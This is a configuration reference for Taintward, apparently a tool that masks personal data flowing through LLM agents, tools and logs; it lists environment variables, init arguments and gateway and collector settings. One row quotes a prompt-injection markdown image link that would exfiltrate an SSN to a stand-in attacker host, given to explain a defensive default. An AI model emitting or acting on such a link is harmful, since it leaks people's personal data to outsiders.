# Configuration and environment variables

!!! abstract "In short"

    Every setting in one place. Most of them are environment variables. The
    rest are `tw.init()` arguments, the gateway YAML file, or the collector and
    Helm values. Use the search box (or your browser's find) to jump to a name.

Taintward is configured in four places:

1. environment variables (this page), read by the SDK, the gateway, the
   evidence tools and the collector image;
2. `tw.init()` arguments in your code (below, and
   [SDK integrations](../integrations.md));
3. the gateway YAML file ([MCP gateway, Config reference](../mcp-gateway.md#config-reference));
4. the collector YAML and the Helm values ([Policy collector](../guides/collector.md),
   [Kubernetes and Helm, Main values](../deploy-kubernetes.md#main-values)).

## Environment variables

**On/off values.** Variables marked "flag" accept `1`, `true`, `yes`, `on`
and `0`, `false`, `no`, `off` (any case). Unset or empty gives the default.
Any other value also gives the default and logs a warning, so a typo never
turns a safety setting off. `TAINTWARD_ALLOW_DEMO_KEY` is the exception: it
is on only for the exact value `1`.

**When they are read.** SDK flags (`TAINTWARD_DRY_RUN`,
`TAINTWARD_MASK_IN_SDK`, `TAINTWARD_FAIL_CLOSED`) and the detection settings
are read once, when the module is first imported. Set them in the process
environment before the process starts, not with `os.environ` from code that
runs after `import taintward`.

### SDK: enforcement

| variable | type | default | meaning | read in |
|---|---|---|---|---|
| `TAINTWARD_DRY_RUN` | flag | off | audit mode for the SDK: violations are recorded (`taintward.dry_run=true`) but sinks get the raw input, including the LLM. Spans are still masked. See [Audit mode first, then enforce](../recipes/audit-then-enforce.md) | `taintward/sdk/instrumentation.py` |
| `TAINTWARD_MASK_IN_SDK` | flag | on | mask tool input stored on spans inside the process. Turn off only when a trusted sidecar collector on the same host does the masking. Tool output is masked in the process either way, because the collector only knows regex types | `taintward/sdk/instrumentation.py` |
| `TAINTWARD_RESTORE_IN_URLS` | flag | off | also restore placeholders inside link and image addresses in the model's answer. Off, an injected `![x](https://attacker.example/?d=<SSN_1>)` keeps the placeholder. Same as `Ward(placeholder_restore_in_urls=True)` and the TypeScript `restoreInUrls` option. Read on each new placeholder map | `taintward/sdk/placeholders.py` |
| `TAINTWARD_FAIL_CLOSED` | flag | off | refuse calls to `external`, `llm`, `log` and `rag` sinks while detection is degraded (spaCy or Presidio failed to load). The SDK raises `DetectionDegradedError`; the gateway returns an MCP error | `taintward/sdk/instrumentation.py`, `taintward/gateway/server.py` |

### SDK: detection

| variable | type | default | meaning | read in |
|---|---|---|---|---|
| `TAINTWARD_PII_EXTRA_TYPES` | comma list | empty | entity types that are ignored by default and should count as PII again. The ignored set is `DATE_TIME`, `ORGANIZATION`, `URL`, `NRP`, `MEDICAL_LICENSE`, `UUID`. Example: `DATE_TIME,URL` | `taintward/sdk/detect.py` |
| `TAINTWARD_LOCATION_ALONE` | flag | off | `1`: a place name (`LOCATION`) with nothing else sensitive in the same value counts as PII, as before 0.4. Off: it counts only next to other sensitive data; street addresses always count. Same as `detect.set_location_alone()`. Read at import | `taintward/sdk/detect.py` |
| `TAINTWARD_SPLIT_VALUES` | flag | on | join sibling values whose keys share their first word (`ssn_area`, `ssn_group`, ...), or the items of a list of 2 to 8, and mark the parts when the joined value is an SSN, a card number, an IBAN or an AWS key. `0`: each part is read on its own, as in 0.3. Same as `detect.set_split_values()`. Python reads it at import, the TypeScript SDK on each call | `taintward/sdk/_split.py`, `packages/taintward-js/src/detect/split.ts` |
| `TAINTWARD_JSON_TEXT` | flag | on | read a string that holds a JSON object or array (`json.dumps(rows)` from a tool) key by key, each value with its key as context; hits are still given as spans of the string. A document inside a string of another one is read the same way, and `"key": "value"` pairs in other text get the key rules for secrets and names. A key twice in one object or nesting over 100 levels is read as plain text. `0`: every string is read as plain text, as in 0.3. Same as `detect.set_json_text()`. Python reads it at import, the TypeScript SDK on each call | `taintward/sdk/detect.py`, `taintward/sdk/_jsondoc.py`, `packages/taintward-js/src/detect/jsondoc.ts` |
| `TAINTWARD_KEY_NAMES` | flag | on | find a person's name by its JSON key: the whole value under `first_name`, `surname`, `full_name`, `vorname` and the like, a full name under `customer`, `owner`, `assignee`, `created_by` and the like, and under a plain `name` when another key of the same object says it is a person (`email`, `date_of_birth`) or when its words make up the email address next to it (`sofia.khan@`). `0`: names are left to spaCy alone, as in 0.3. Under a key such as `customer` a company named after people (`Hewlett Packard`) is also taken for a name. Same as `detect.set_key_names()`. Read at import | `taintward/sdk/detect.py`, `taintward/sdk/_names.py` |
| `TAINTWARD_DETECT_CACHE_SIZE` | integer | `4096` | entries in the per-value detection cache (hashes only, never raw text). `0` turns the cache off | `taintward/sdk/detect.py` |
| `TAINTWARD_NER_THREADS` | integer | `2` (`1` on one CPU) | threads spaCy may use for one big batch (16,000 characters or more of text to read for names). spaCy's heavy maths runs outside the GIL, so 2 threads take about 0.6 of the time; the result is the same. `1` turns it off. Read on each big batch | `taintward/sdk/detect.py` |
| `TAINTWARD_NER_MODEL` | string | `en_core_web_sm` | spaCy model for names and places in English text. `en_core_web_md` finds more English names at the same speed, with about 230 MB more memory ([numbers](../benchmark.md#round-13-the-same-rules-in-both-sdks-and-a-larger-name-model)). Install it first (`python -m spacy download en_core_web_md`): with a model that is not installed, detection runs on patterns only. Read when the detector loads | `taintward/sdk/detect.py` |
| `TAINTWARD_NER_MULTILINGUAL_MODEL` | string | `xx_ent_wiki_sm` | spaCy model for names and places in text that is not English (a function-word count decides). Used when it is installed; `off` turns it off and all text uses the English model. Read when the detector loads | `taintward/sdk/detect.py` |
| `TAINTWARD_DETECT_MAX_CHARS` | integer | `500000` | longest value that is scanned. A longer value is not scanned and is treated as one secret (`OVERSIZE_VALUE`): masked for tools and logs, `<TOO_LARGE_1>` for the model. `0` turns the limit off. Read on each call. The TypeScript SDK reads the same variable | `taintward/sdk/detect.py`, `packages/taintward-js/src/detect/index.ts` |

### Keys and the token vault

| variable | type | default | meaning | read in |
|---|---|---|---|---|
| `TAINTWARD_FPE_KEY` | hex, 32, 48 or 64 chars | unset: a random key per process, with a warning | AES key for FF1 reversible tokens. Same value on every replica that must reverse the same tokens | `taintward/sdk/redact.py` |
| `TAINTWARD_FPE_KEY_ID` | string | a short hash of the key | label stored next to each token in the vault, for rotation | `taintward/sdk/redact.py` |
| `TAINTWARD_ALLOW_DEMO_KEY` | exactly `1` | unset | use the public demo key from the code when `TAINTWARD_FPE_KEY` is unset. Demos and tests only | `taintward/sdk/redact.py` |
| `TAINTWARD_VAULT` | URL | `memory` | where token to value mappings are kept: `memory`, `sqlite:///abs/path.db`, `postgresql://user:pass@host:5432/db`, `redis://host:6379/0` (`rediss://` for TLS) | `taintward/sdk/vault.py` |
| `TAINTWARD_VAULT_KEY` | hex, 32, 48 or 64 chars | unset | AES-256-GCM key that encrypts originals at rest. Required by the SQLite, Postgres and Redis vaults, which refuse to start without it or with a value equal to `TAINTWARD_FPE_KEY` | `taintward/sdk/vault.py` |
| `TAINTWARD_VAULT_KEY_ID` | string | a short hash of the key | id stored in each sealed vault row | `taintward/sdk/keys.py` |
| `TAINTWARD_VAULT_KEY_PREVIOUS` | comma list of hex keys | empty | older vault keys, used only to open rows during a rotation | `taintward/sdk/keys.py` |
| `TAINTWARD_KEYS_KMS_ONLY` | flag | off | every key must be wrapped by a KMS: plain keys in the ring, `TAINTWARD_FPE_KEY` / `TAINTWARD_VAULT_KEY`, keys passed in code, the demo key and the random per-process key are refused. `"kms_only": true` in the ring does the same | `taintward/sdk/keys.py` |
| `TAINTWARD_KEYS_RELOAD_SECONDS` | number | `0` | read a file or Vault key ring again after this many seconds, so the vault uses a rotated key without a restart. `0`: once per process | `taintward/sdk/keys.py`, `taintward/sdk/vault.py` |
| `TAINTWARD_KEYS` | `env`, `file:<path>` or `vault-kv:<mount>/<path>` | `env` | key ring source. Its active keys are used when `TAINTWARD_FPE_KEY` / `TAINTWARD_VAULT_KEY` are unset; its other keys stay readable. Keys in it can be wrapped by AWS KMS, GCP KMS or Vault Transit | `taintward/sdk/keys.py` |
| `VAULT_ADDR`, `VAULT_TOKEN`, `VAULT_TOKEN_FILE`, `VAULT_NAMESPACE`, `VAULT_CACERT` | standard HashiCorp Vault settings | unset | used by `vault-kv:` rings and `vault-transit:` wrapped keys | `taintward/sdk/keys.py` |

Details: [Redaction crypto and the vault](../redaction-crypto.md),
[Key management and rotation](../key-management.md).

### MCP gateway

| variable | type | default | meaning | read in |
|---|---|---|---|---|
| `TAINTWARD_GATEWAY_TOKEN` | string | unset: no auth | HTTP mode: every request except `/healthz` needs `Authorization: Bearer <token>`. Without it (and without `TAINTWARD_GATEWAY_TOKENS`) the gateway logs a warning when it listens on anything other than localhost | `taintward/gateway/__main__.py` |
| `TAINTWARD_GATEWAY_TOKENS` | `name:token` comma list | unset | HTTP mode: one token per client. The gateway names the client from its token and keeps its taint per client as well as per session | `taintward/gateway/__main__.py`, `taintward/gateway/http.py` |
| `TAINTWARD_SESSION_STORE` | `memory` or Redis URL | the config's `session_store` (`memory`) | where session taint is kept; overrides the config file. Use Redis with more than one replica | `taintward/gateway/server.py` |
| `TAINTWARD_OTLP_ENDPOINT` | URL | unset: no spans exported | OTLP/HTTP traces endpoint, the default of `--otlp-endpoint` | `taintward/gateway/__main__.py` |
| `TAINTWARD_HR_OUTBOX` | path | unset | example HR server only: also append each `send_email` call to this file, so tests can see what reached the tool | `taintward/gateway/examples/hr_server.py` |

The gateway also uses `TAINTWARD_FAIL_CLOSED`, the key and vault variables
above (for reversible tokens of `internal` tools) and the detection
settings.

### Evidence log and report

| variable | type | default | meaning | read in |
|---|---|---|---|---|
| `TAINTWARD_EVIDENCE_LOG` | path | `violations.logl` in the current directory | single-file evidence log, the default of `--log-file` | `taintward/evidence/log.py` |
| `TAINTWARD_EVIDENCE_DIR` | path | unset | sharded evidence log directory, the default of `--evidence-dir` | `taintward/evidence/log.py` |
| `TAINTWARD_EVIDENCE_KEY_FILE` | path | unset | Ed25519 private key (PEM) for signing checkpoints, used when `--private-key` is not given | `taintward/evidence/checkpoint.py` |
| `TAINTWARD_EVIDENCE_KEY` | PEM text or 64 hex chars | unset | the private key itself; used when neither `--private-key` nor `TAINTWARD_EVIDENCE_KEY_FILE` is set | `taintward/evidence/checkpoint.py` |
| `TAINTWARD_EVIDENCE_PUBLIC_KEY_FILE` | path | unset | public key (PEM) for verification, used when `--public-key` is not given | `taintward/evidence/checkpoint.py` |
| `TAINTWARD_EVIDENCE_PUBLIC_KEY` | PEM text or 64 hex chars | unset | the public key itself | `taintward/evidence/checkpoint.py` |
| `TAINTWARD_REPORT_KEY` | string | unset: a new random key per report | secret key for the HMAC fingerprints of findings in the report. Set it to match fingerprints across reports; keep it secret, since with it a fingerprint can be checked against guesses | `taintward/evidence/report.py` |

### Control plane and tenants

| variable | type | default | meaning | read in |
|---|---|---|---|---|
| `TAINTWARD_TENANT` | letters, digits, `.`, `_`, `-` | unset | the tenant this process belongs to: recorded as `taintward.tenant` on the resource and on every span, and used to keep this tenant's rows apart in a shared vault (SQLite, Postgres, Redis) | `taintward/sdk/instrumentation.py`, `taintward/sdk/vault.py` |
| `TAINTWARD_CONTROL_URL` | URL | unset | control plane address. When set, `tw.init()` takes the tool map from it and sends spans to it (unless you give `endpoint`) | `taintward/sdk/control.py`, `taintward/sdk/integrations/__init__.py` |
| `TAINTWARD_CONTROL_TOKEN` | string | unset | an `agent` token of your tenant | `taintward/sdk/control.py` |
| `TAINTWARD_CONTROL_CACHE` | path | unset | file for the last policy received, used when the control plane cannot be reached at start | `taintward/sdk/control.py` |
| `TAINTWARD_CONTROL_REFRESH_SECONDS` | number | unset: policy read once at start | check for a new policy version this often | `taintward/sdk/control.py` |

Details: [Control plane and tenants](../control-plane.md).

### Collector image

These are read by `collector/config.docker.yaml` and
`collector/config.gateway-tier.yaml`, not by Python.

| variable | default | meaning |
|---|---|---|
| `OTLP_EXPORT_ENDPOINT` | `jaeger:4317` (set in the image) | backend for checked spans, OTLP gRPC `host:port`, plain text |
| `TAINTWARD_TRACE_EXPORTERS` | `[otlp_grpc/backend, debug]` | exporters of the traces pipeline, as a YAML list; add `file` for OTLP JSON lines |
| `TAINTWARD_FILE_EXPORT_PATH` | `/var/lib/taintward/spans.jsonl` | output of the `file` exporter |
| `TAINTWARD_MEMORY_LIMIT_MIB` | `400` | `memory_limiter` hard limit, about 80% of the container memory limit |
| `TAINTWARD_POLICY_TIER_HOST` | none, required by the routing tier | DNS name resolving to every policy tier pod (a headless Service) |
| `TAINTWARD_POLICY_TIER_PORT` | `4317` | OTLP gRPC port of the policy tier |

### Demo and tests only

| variable | default | meaning |
|---|---|---|
| `COLLECTOR_ENDPOINT` | `http://taintward-collector:4319/v1/traces` | where the Docker demo sends spans |
| `COLLECTOR_WAIT_SECONDS` | `60` | how long the Docker demo waits for the collector |
| `OPENAI_API_KEY` | unset | demo HR bot with `--llm real` |
| `TAINTWARD_SKIP_LATENCY_TEST` | off | skip `tests/test_detect_latency.py` |
| `TAINTWARD_LATENCY_BOUND_MS` | `50` | median bound in that test |

## `tw.init()` arguments

`tw.init(service_name, endpoint=None, destinations=None, *, ...)` configures
the SDK once per process and returns the global `Ward`.

| argument | default | meaning |
|---|---|---|
| `service_name` | required | OTel `service.name` of the spans |
| `endpoint` | `http://localhost:4318/v1/traces` | OTLP/HTTP traces URL |
| `destinations` | `{}` | tool name to destination: `"internal"`, `("external", "us")`, or `{"destination": ..., "jurisdiction": ..., "allow": [...]}` |
| `default_destination` | `"external"` | destination of tools not in the map |
| `default_jurisdiction` | `""` | jurisdiction of tools not in the map |
| `llm_jurisdiction` | `""` | jurisdiction on LLM spans, for the transfer rule |
| `console` | `False` | also print spans to stdout |
| `tracer` | `None` | use this tracer and skip the global tracing setup |
| `placeholders` | `True` | send `<PERSON_1>` style placeholders to the LLM; `False` sends masks |
| `placeholder_vault` | `None` | a vault (`taintward.sdk.vault.get_vault(...)`) for placeholders of long conversations, used with `tw.run(conversation_id=...)` |
| `placeholder_ttl` | `None` | lifetime in seconds of those vault entries |
| `placeholder_instruction` | `True` | add one system line that lists the placeholders in the request and asks the model to copy them exactly |
| `placeholder_strict` | `False` | raise `PlaceholderRestoreError` when the answer has a placeholder that was lost or is unknown, instead of a warning |
| `tenant` | `TAINTWARD_TENANT` | tenant recorded as `taintward.tenant` on every span |
| `control` | on when `TAINTWARD_CONTROL_URL` is set | take the tool map from the [control plane](../control-plane.md) and send spans to it; pass no `destinations` then |

Valid destinations are `internal`, `external`, `llm`, `log` and `rag`. A typo
raises `ValueError` at startup.

## Gateway config file

Full reference with every field: [MCP gateway, Config reference](../mcp-gateway.md#config-reference).
Short form:

| key | default | meaning |
|---|---|---|
| `service_name` | `taintward-mcp-gateway` | OTel `service.name` |
| `session_store` | `memory` | `memory` or `redis://...`; `TAINTWARD_SESSION_STORE` overrides it |
| `session_ttl` | `86400` | seconds a session's taint is kept after last use |
| `upstreams[]` | required | `name` plus `command`/`args`/`env`/`cwd` (stdio) or `url` (streamable HTTP); optional `prefix` |
| `defaults` | `destination: external`, `mode: redact`, `redact_results: true` | used when no rule matches |
| `tools[]` | `[]` | rules, first match wins: `match` (glob), `upstream`, `destination`, `jurisdiction`, `mode` (`redact`, `block`, `audit`), `redact_results`, `passthrough_args` |

## Collector processor

| option | default | meaning |
|---|---|---|
| `policy_path` | empty: the embedded policy | Rego file loaded at startup |
| `decision_cache_size` | `4096` | cached policy decisions; `0` evaluates every span |
